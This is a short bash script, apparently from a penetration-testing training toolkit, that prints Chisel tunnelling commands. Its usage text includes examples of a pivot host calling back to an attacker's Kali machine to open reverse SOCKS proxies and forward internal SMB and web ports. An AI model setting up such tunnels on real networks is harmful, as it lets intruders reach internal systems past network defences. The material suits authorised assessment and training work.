#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Chisel Command Helper
#
# Usage:
#   ./chisel_helper.sh server   <BIND_PORT> [--reverse]
#   ./chisel_helper.sh client   <SERVER_HOST> <SERVER_PORT> <LOCAL_PORT> <TARGET_HOST> <TARGET_PORT>
#   ./chisel_helper.sh rev-port <SERVER_HOST> <SERVER_PORT> <REMOTE_PORT> <TARGET_HOST> <TARGET_PORT>
#   ./chisel_helper.sh socks    <SERVER_HOST> <SERVER_PORT> <SOCKS_PORT>
#   ./chisel_helper.sh rev-socks <SERVER_HOST> <SERVER_PORT> [SOCKS_PORT]
#   ./chisel_helper.sh all
#
# Authorized lab/assessment environments only.
# Generates commands for a manually controlled tunnel; does not execute them.
# ============================================================

set -u

usage() {
    cat <<'EOF'
Usage:
  ./chisel_helper.sh server    <BIND_PORT> [--reverse]
  ./chisel_helper.sh client    <SERVER_HOST> <SERVER_PORT> <LOCAL_PORT> <TARGET_HOST> <TARGET_PORT>
  ./chisel_helper.sh rev-port  <SERVER_HOST> <SERVER_PORT> <REMOTE_PORT> <TARGET_HOST> <TARGET_PORT>
  ./chisel_helper.sh socks     <SERVER_HOST> <SERVER_PORT> <SOCKS_PORT>
  ./chisel_helper.sh rev-socks <SERVER_HOST> <SERVER_PORT> [SOCKS_PORT]
  ./chisel_helper.sh all

Examples:
  Reverse Server (on Kali/Attacker):
    chisel server --reverse --port 8000

  Reverse SOCKS (on Pivot - connects back to Kali):
    chisel client 10.10.14.2:8000 R:socks
    chisel client 10.10.14.2:8000 R:1080:socks

  Reverse Port Forward (e.g. expose internal SMB/Web):
    chisel client 10.10.14.2:8000 R:4445:172.16.20.20:445
    chisel client 10.10.14.2:8000 R:8080:172.16.20.20:80

  Standard Forward:
    chisel client 10.10.10.5:8000 8080:172.16.20.10:80
EOF
}

MODE="${1:-all}"
shift || true

case "$MODE" in
    server)
        PORT="${1:-8000}"
        REV="${2:---reverse}"
        printf 'chisel server %s --port %s\n' "$REV" "$PORT"
        ;;
    client)
        [[ $# -ge 5 ]] || { usage; exit 1; }
        SERVER="$1"; SPORT="$2"; LPORT="$3"; THOST="$4"; TPORT="$5"
        printf 'chisel client %s:%s %s:%s:%s\n' "$SERVER" "$SPORT" "$LPORT" "$THOST" "$TPORT"
        ;;
    rev-port)
        [[ $# -ge 5 ]] || { usage; exit 1; }
        SERVER="$1"; SPORT="$2"; RPORT="$3"; THOST="$4"; TPORT="$5"
        printf 'chisel client %s:%s R:%s:%s:%s\n' "$SERVER" "$SPORT" "$RPORT" "$THOST" "$TPORT"
        ;;
    socks)
        [[ $# -ge 3 ]] || { usage; exit 1; }
        SERVER="$1"; SPORT="$2"; SOCKS="$3"
        printf 'chisel client %s:%s %s:socks\n' "$SERVER" "$SPORT" "$SOCKS"
        ;;
    rev-socks)
        [[ $# -ge 2 ]] || { usage; exit 1; }
        SERVER="$1"; SPORT="$2"; SOCKS="${3:-socks}"
        if [[ "$SOCKS" == "socks" ]]; then
            printf 'chisel client %s:%s R:socks\n' "$SERVER" "$SPORT"
        else
            printf 'chisel client %s:%s R:%s:socks\n' "$SERVER" "$SPORT" "$SOCKS"
        fi
        ;;
    all)
        usage
        ;;
    *)
        usage
        exit 1
        ;;
esac